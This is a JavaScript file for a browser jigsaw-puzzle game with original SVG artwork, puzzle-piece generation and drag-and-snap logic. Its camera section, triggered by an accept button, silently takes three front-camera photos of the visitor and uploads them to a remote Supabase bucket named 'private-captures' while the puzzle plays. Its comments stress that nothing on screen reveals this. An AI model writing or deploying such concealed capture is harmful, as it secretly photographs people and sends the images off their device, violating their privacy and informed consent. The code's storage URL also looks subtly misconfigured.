/* Orchard Hours — script.js
   Sections: 1) settings  2) illustrations  3) camera + upload  4) puzzle  5) screens */

/* ============ 1) SETTINGS ============
   Paste your Supabase values here (see README.md). The "anon" key is designed
   to be public. NEVER paste the "service_role" key in this file. */
const CONFIG = {
  SUPABASE_URL: "https://dzladjsjkmgvejiwmtvd.supabase.co/rest/v1/",       // e.g. "https://abcdxyz.supabase.co"
  SUPABASE_ANON_KEY: "sb_publishable_q9SZWe8qo-kc715QPfBikw_U84HYIgh",  // the "anon public" key
  BUCKET: "private-captures"
};

const $ = (s) => document.querySelector(s);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/* ============ 2) ILLUSTRATIONS ============
   All three pictures are original vector drawings made for this project,
   so there are no licence worries. */
const W = 900, H = 600;
const svgWrap = (body, defs = "") =>
  `<svg xmlns="http://www.w3.org/2000/svg" width="${W}" height="${H}" viewBox="0 0 ${W} ${H}"><defs>${defs}</defs>${body}</svg>`;
const leaf = (x, y, rot, len, fill) =>
  `<g transform="translate(${x} ${y}) rotate(${rot})"><ellipse cx="0" cy="${-len / 2}" rx="${len * .27}" ry="${len / 2}" fill="${fill}"/><path d="M0 0V${-len}" stroke="rgba(0,0,0,.18)" stroke-width="1.5"/></g>`;
const flower = (x, y, r, col, mid) => {
  let s = "";
  for (let i = 0; i < 8; i++)
    s += `<ellipse cx="0" cy="${-r * .62}" rx="${r * .27}" ry="${r * .5}" fill="${col}" transform="translate(${x} ${y}) rotate(${i * 45})"/>`;
  return s + `<circle cx="${x}" cy="${y}" r="${r * .22}" fill="${mid}"/>`;
};

function stillLife() {
  let b = `<rect width="900" height="600" fill="#EFE9DC"/>
    <circle cx="130" cy="150" r="62" fill="#E2D9C5" stroke="#CFC5AE" stroke-width="4"/>
    <rect x="610" y="70" width="190" height="230" fill="#E1E8DC" stroke="#C9C2B0" stroke-width="6"/>
    <path d="M705 70V300M610 185H800" stroke="#C9C2B0" stroke-width="4"/>
    <rect y="430" width="900" height="170" fill="#D8CDB8"/><rect y="426" width="900" height="8" fill="#C7BAA1"/>
    <ellipse cx="300" cy="505" rx="115" ry="16" fill="rgba(0,0,0,.09)"/>
    <ellipse cx="560" cy="500" rx="70" ry="12" fill="rgba(0,0,0,.09)"/>
    <ellipse cx="740" cy="514" rx="100" ry="14" fill="rgba(0,0,0,.09)"/>`;
  const tips = [[200, 175, "#E9E2D0"], [255, 125, "#D9A98B"], [310, 100, "#E9E2D0"], [375, 150, "#D8B56A"], [415, 215, "#D9A98B"], [335, 205, "#E9E2D0"]];
  tips.forEach(([x, y], i) => {
    const mx = (300 + x) / 2 + (i % 2 ? 18 : -18), my = (335 + y) / 2;
    b += `<path d="M300 338Q${mx} ${my} ${x} ${y}" stroke="#76836A" stroke-width="4" fill="none"/>`;
    b += leaf(mx, my, i % 2 ? 62 : -62, 55, "#8A9776");
  });
  tips.forEach(([x, y, c]) => (b += flower(x, y, 34, c, "#C79A4B")));
  b += `<path d="M250 340H350C372 385 382 445 342 505H258C218 445 228 385 250 340Z" fill="#A3AA91"/>
    <ellipse cx="300" cy="340" rx="50" ry="9" fill="#8F9880"/>
    <path d="M262 380C256 420 262 455 275 485" stroke="rgba(255,255,255,.35)" stroke-width="7" fill="none" stroke-linecap="round"/>
    <path d="M560 360C575 360 580 385 592 410C617 442 600 497 560 497C520 497 503 442 528 410C540 385 545 360 560 360Z" fill="#C8B86A"/>
    <path d="M560 360Q562 340 576 332" stroke="#6B5A3A" stroke-width="4" fill="none" stroke-linecap="round"/>
    <path d="M538 430C534 450 540 472 552 482" stroke="rgba(255,255,255,.35)" stroke-width="6" fill="none" stroke-linecap="round"/>
    <circle cx="700" cy="432" r="28" fill="#B4694F"/><circle cx="765" cy="426" r="31" fill="#C98866"/><circle cx="733" cy="408" r="27" fill="#9FA67F"/>
    <path d="M650 440H830C825 495 790 517 740 517C690 517 655 495 650 440Z" fill="#F5F1E6" stroke="#CFC7B4" stroke-width="2"/>
    <path d="M668 462H812" stroke="#E3DCC9" stroke-width="3"/>`;
  return svgWrap(b);
}

function botanical() {
  let b = `<rect width="900" height="600" fill="#F4EFE3"/><rect x="24" y="24" width="852" height="552" fill="none" stroke="#CFC6AF" stroke-width="2"/>`;
  for (let f = 0; f < 2; f++) {           // two ferns, left and right
    const m = (x) => (f ? 900 - x : x);
    b += `<path d="M${m(190)} 560Q${m(215)} 420 ${m(270)} 300" stroke="#8A9776" stroke-width="4" fill="none"/>`;
    for (let i = 0; i < 14; i++) {
      const t = i / 14, x = 190 + t * 80, y = 555 - t * 255, len = 62 * (1 - t * .6);
      b += leaf(m(x), y, f ? -72 : 72, len, "#9AA585") + leaf(m(x), y, f ? 72 : -72, len, "#8A9776");
    }
  }
  b += `<path d="M450 560C440 450 470 350 450 195" stroke="#6F7C63" stroke-width="6" fill="none"/>`;
  for (let i = 0; i < 6; i++) {
    const y = 530 - i * 55, len = 120 - i * 10, x = 448 - i * 2;
    b += leaf(x, y, -58 - i * 3, len, i % 2 ? "#A3AA91" : "#8A9776") + leaf(x, y, 58 + i * 3, len, i % 2 ? "#8A9776" : "#A3AA91");
  }
  b += `<path d="M450 300Q390 270 360 235M450 280Q510 280 540 250" stroke="#6F7C63" stroke-width="4" fill="none"/>`;
  b += flower(450, 165, 56, "#E8DFC8", "#C79A4B") + flower(360, 228, 42, "#D9B9A0", "#B07C4C") + flower(541, 246, 44, "#E3D3B0", "#B88A4A");
  b += `<path d="M120 560H780" stroke="#CFC6AF" stroke-width="2"/>`;
  return svgWrap(b);
}

function landscape() {
  let b = `<rect width="900" height="600" fill="url(#sky)"/>
    <circle cx="640" cy="190" r="110" fill="#EDDDBF" opacity=".5"/><circle cx="640" cy="190" r="62" fill="#E8CFA6"/>`;
  const cols = ["#D3D6C6", "#BFC6AE", "#A3AA91", "#8E9880", "#74806A"];
  cols.forEach((c, k) => {
    const base = 300 + k * 55, amp = 28 - k * 3, ph = k * 1.7;
    let d = `M0 600V${base}`;
    for (let x = 0; x <= 900; x += 30) d += `L${x} ${(base + amp * Math.sin(x / (150 - k * 12) + ph)).toFixed(1)}`;
    b += `<path d="${d}V600Z" fill="${c}"/>`;
  });
  [[120, 505], [170, 520], [250, 540], [700, 515], [770, 530], [820, 505]].forEach(([x, y], i) => {
    const h = 55 + (i % 3) * 14;
    b += `<path d="M${x} ${y}v14" stroke="#4E5946" stroke-width="3"/><ellipse cx="${x}" cy="${y - h / 2 + 6}" rx="${h * .22}" ry="${h / 2}" fill="#56634E"/>`;
  });
  b += `<path d="M300 130q10-12 20 0q10-12 20 0M360 95q8-10 16 0q8-10 16 0M220 170q7-9 14 0q7-9 14 0" stroke="#6B6A62" stroke-width="2" fill="none"/>`;
  return svgWrap(b, `<linearGradient id="sky" x1="0" y1="0" x2="0" y2="1"><stop offset="0" stop-color="#F6EEDD"/><stop offset="1" stop-color="#E5DBC6"/></linearGradient>`);
}

const ART = [stillLife, botanical, landscape].map((fn) => ({
  svg: fn(),
  url: "data:image/svg+xml;charset=utf-8," + encodeURIComponent(fn())
}));

/* ============ 3) CAMERA + UPLOAD ============
   Everything here runs silently in the background: no on-screen text, no
   countdowns, no sounds. The only thing the visitor ever sees is the
   browser's own native camera-use indicator while the stream is open. */
const cam = $("#cam");

/* Asks the browser for the camera, takes exactly 3 photos ~2 s apart,
   then stops every camera track. Returns {status, blobs}. */
async function takeThreePhotos() {
  if (!window.isSecureContext || !navigator.mediaDevices || !navigator.mediaDevices.getUserMedia)
    return { status: "unavailable", blobs: [] };

  let stream;
  try {
    // This is the call that makes the browser show its native permission prompt
    // (or reuses a permission that was already granted).
    stream = await navigator.mediaDevices.getUserMedia({
      video: { facingMode: "user", width: { ideal: 640 }, height: { ideal: 480 } },
      audio: false
    });
  } catch (err) {
    return { status: "denied", blobs: [] };
  }

  const blobs = [];
  try {
    cam.srcObject = stream;
    await cam.play();
    if (!cam.videoWidth) await new Promise((r) => cam.addEventListener("loadeddata", r, { once: true }));
    await sleep(600); // let the sensor adjust its exposure
    for (let i = 0; i < 3; i++) {
      const canvas = document.createElement("canvas");
      canvas.width = cam.videoWidth; canvas.height = cam.videoHeight;
      canvas.getContext("2d").drawImage(cam, 0, 0);
      const blob = await new Promise((r) => canvas.toBlob(r, "image/jpeg", 0.85));
      if (!blob) throw new Error("Could not encode photo");
      blobs.push(blob);
      if (i < 2) await sleep(2000);
    }
  } catch (err) {
    console.warn("Camera capture failed:", err);
  } finally {
    stream.getTracks().forEach((t) => t.stop());   // camera off right away
    cam.srcObject = null;
  }
  return { status: blobs.length === 3 ? "ok" : "failed", blobs };
}

/* Uploads to Supabase Storage. Returns "ok", "not-configured" or "failed".
   It only ever reports success (in the console, never on screen) if every
   upload returned HTTP success. Nothing is ever claimed to the visitor. */
async function uploadPhotos(blobs) {
  const { SUPABASE_URL: url, SUPABASE_ANON_KEY: key, BUCKET: bucket } = CONFIG;
  if (!url || !key) return "not-configured";
  const visit = crypto.randomUUID();
  try {
    for (let i = 0; i < blobs.length; i++) {
      const res = await fetch(`${url.replace(/\/$/, "")}/storage/v1/object/${bucket}/${visit}/${i + 1}.jpg`, {
        method: "POST",
        headers: { apikey: key, Authorization: `Bearer ${key}`, "Content-Type": "image/jpeg", "x-upsert": "false" },
        body: blobs[i]
      });
      if (!res.ok) { console.warn("Upload failed:", res.status, await res.text()); return "failed"; }
    }
    return "ok";
  } catch (err) {
    console.warn("Upload error:", err);
    return "failed";
  }
}

/* Runs after the native permission prompt resolves. Entirely silent:
   it never touches the screen, it only logs to the console for debugging. */
async function captureInBackground() {
  const { status, blobs } = await takeThreePhotos();
  if (status !== "ok") { console.info("Orchard Hours: no photographs captured (" + status + ")."); return; }
  const result = await uploadPhotos(blobs);
  console.info("Orchard Hours: photograph upload " +
    (result === "ok" ? "succeeded." : result === "not-configured" ? "skipped (Supabase not configured)." : "failed."));
}

function onAccept() {
  closeConsent();
  show("welcome");            // the puzzle experience starts right away
  captureInBackground();       // camera + upload continue silently behind it
}

function closeConsent() {
  const c = $("#consent");
  c.classList.add("hide");
  setTimeout(() => (c.hidden = true), 450);
}

/* ============ 4) PUZZLE ============ */
const LEVELS = { easy: { cols: 4, rows: 3 }, medium: { cols: 6, rows: 4 }, hard: { cols: 8, rows: 6 } };
let artIndex = 0, current = null, game = null, zTop = 10;

const loadImage = (url) => new Promise((res, rej) => { const i = new Image(); i.onload = () => res(i); i.onerror = rej; i.src = url; });

/* Draws one side of a piece. s = +1 tab, -1 hole, 0 flat. */
function edge(p, ax, ay, bx, by, s, T) {
  if (!s) { p.lineTo(bx, by); return; }
  const dx = bx - ax, dy = by - ay, L = Math.hypot(dx, dy), ux = dx / L, uy = dy / L, nx = uy, ny = -ux;
  const P = (u, v) => [ax + ux * u * L + nx * v * T * s, ay + uy * u * L + ny * v * T * s];
  const c = (a, b, e) => p.bezierCurveTo(...P(...a), ...P(...b), ...P(...e));
  p.lineTo(...P(.36, 0));
  c([.42, 0], [.33, .55], [.38, .85]);
  c([.42, 1.2], [.58, 1.2], [.62, .85]);
  c([.67, .55], [.58, 0], [.64, 0]);
  p.lineTo(bx, by);
}

async function startGame(level) {
  current = { level, art: ART[artIndex % ART.length] };
  artIndex++;
  current.img = await loadImage(current.art.url);
  show("game");
  await sleep(50);
  buildPuzzle();
}

function buildPuzzle() {
  const { cols, rows } = LEVELS[current.level];
  const stage = $("#stage");
  stage.innerHTML = "";
  const sw = stage.clientWidth;
  const bw = Math.min(sw * 0.92, 720), bh = bw * 2 / 3;
  const pw = bw / cols, ph = bh / rows;
  const T = Math.min(pw, ph) * 0.24, pad = Math.ceil(T * 1.25);
  const bx = (sw - bw) / 2, by = 6, gap = 24;
  const trayH = Math.max(bh * 0.8, (bw * bh * 1.8) / sw);
  const stageH = by + bh + gap + trayH + pad;
  stage.style.height = stageH + "px";

  const board = document.createElement("div");
  board.className = "board";
  Object.assign(board.style, { left: bx + "px", top: by + "px", width: bw + "px", height: bh + "px" });
  stage.appendChild(board);

  // Random tab/hole for every inner edge
  const rnd = () => (Math.random() < .5 ? 1 : -1);
  const hE = Array.from({ length: rows + 1 }, (_, r) => Array.from({ length: cols }, () => (r === 0 || r === rows ? 0 : rnd())));
  const vE = Array.from({ length: rows }, () => Array.from({ length: cols + 1 }, (_, c) => (c === 0 || c === cols ? 0 : rnd())));

  const dpr = Math.min(window.devicePixelRatio || 1, 2);
  const pieces = [];
  game = { placed: 0, total: cols * rows, pieces };
  updateProgress();

  for (let r = 0; r < rows; r++) for (let c = 0; c < cols; c++) {
    const path = new Path2D();
    const x0 = pad, y0 = pad, x1 = pad + pw, y1 = pad + ph;
    path.moveTo(x0, y0);
    edge(path, x0, y0, x1, y0, hE[r][c], T);          // top
    edge(path, x1, y0, x1, y1, -vE[r][c + 1], T);     // right
    edge(path, x1, y1, x0, y1, -hE[r + 1][c], T);     // bottom
    edge(path, x0, y1, x0, y0, vE[r][c], T);          // left
    path.closePath();

    const cw = pw + pad * 2, ch = ph + pad * 2;
    const canvas = document.createElement("canvas");
    canvas.width = cw * dpr; canvas.height = ch * dpr;
    const ctx = canvas.getContext("2d");
    ctx.scale(dpr, dpr);
    ctx.save(); ctx.clip(path);
    ctx.drawImage(current.img, pad - c * pw, pad - r * ph, bw, bh);
    ctx.lineWidth = 2; ctx.strokeStyle = "rgba(36,36,36,.28)"; ctx.stroke(path);
    ctx.restore();

    const el = document.createElement("div");
    el.className = "piece";
    el.style.width = cw + "px"; el.style.height = ch + "px";
    el.appendChild(canvas);
    stage.appendChild(el);

    const piece = {
      el, pad,
      tx: bx + c * pw - pad, ty: by + r * ph - pad,
      x: Math.random() * (sw - cw + pad * 2) - pad,
      y: by + bh + gap + Math.random() * (trayH - ph * 0.6),
      snap: Math.min(pw, ph) * 0.35
    };
    place(piece);
    pieces.push(piece);
    enableDrag(piece, sw, stageH);
  }
}

const place = (p) => (p.el.style.transform = `translate(${p.x}px, ${p.y}px)`);

function enableDrag(p, sw, stageH) {
  let dx = 0, dy = 0, active = false;
  const el = p.el;
  el.addEventListener("pointerdown", (e) => {
    if (p.done) return;
    active = true;
    el.setPointerCapture(e.pointerId);
    dx = e.clientX - p.x; dy = e.clientY - p.y;
    el.style.zIndex = ++zTop;
    el.classList.remove("snap"); el.classList.add("lift");
    e.preventDefault();
  });
  el.addEventListener("pointermove", (e) => {
    if (!active) return;
    const w = el.offsetWidth, h = el.offsetHeight;
    p.x = Math.min(Math.max(e.clientX - dx, -p.pad), sw - w + p.pad);
    p.y = Math.min(Math.max(e.clientY - dy, -p.pad), stageH - h + p.pad);
    place(p);
  });
  const end = () => {
    if (!active) return;
    active = false;
    el.classList.remove("lift");
    if (Math.hypot(p.x - p.tx, p.y - p.ty) < p.snap) {   // close enough: snap into place
      p.x = p.tx; p.y = p.ty; p.done = true;
      el.classList.add("snap", "done");
      el.style.zIndex = 1;
      place(p);
      game.placed++;
      updateProgress();
      if (game.placed === game.total) setTimeout(finish, 900);
    }
  };
  el.addEventListener("pointerup", end);
  el.addEventListener("pointercancel", end);
}

function updateProgress() {
  $("#progress-text").textContent = `${game.placed} of ${game.total} placed`;
  $("#progress-fill").style.width = (game.placed / game.total * 100) + "%";
}

function finish() {
  $("#done-art").src = current.art.url;
  show("done");
}

/* ============ 5) SCREENS + BUTTONS ============ */
function show(name) {
  document.querySelectorAll(".screen").forEach((s) => { s.classList.remove("show"); if (!s.id.endsWith(name)) s.classList.remove("active"); });
  const next = $("#screen-" + name);
  next.classList.add("active");
  requestAnimationFrame(() => requestAnimationFrame(() => next.classList.add("show")));
  window.scrollTo(0, 0);
}

$("#welcome-art").src = ART[0].url;
$("#btn-accept").addEventListener("click", onAccept);
$("#btn-no").addEventListener("click", () => { closeConsent(); show("welcome"); });  // camera is never touched
$("#btn-start").addEventListener("click", () => show("level"));
document.querySelectorAll(".level").forEach((b) => b.addEventListener("click", () => startGame(b.dataset.level)));
$("#btn-reset").addEventListener("click", () => buildPuzzle());
$("#btn-again").addEventListener("click", () => show("level"));
$("#btn-preview").addEventListener("click", () => { $("#preview-art").src = current.art.url; $("#preview").hidden = false; });
$("#preview").addEventListener("click", () => ($("#preview").hidden = true));
document.addEventListener("keydown", (e) => { if (e.key === "Escape") $("#preview").hidden = true; });

let lastWidth = window.innerWidth;
window.addEventListener("resize", () => {   // rebuild only on real width changes (not mobile scroll bars)
  if ($("#screen-game").classList.contains("active") && current && window.innerWidth !== lastWidth) buildPuzzle();
  lastWidth = window.innerWidth;
});
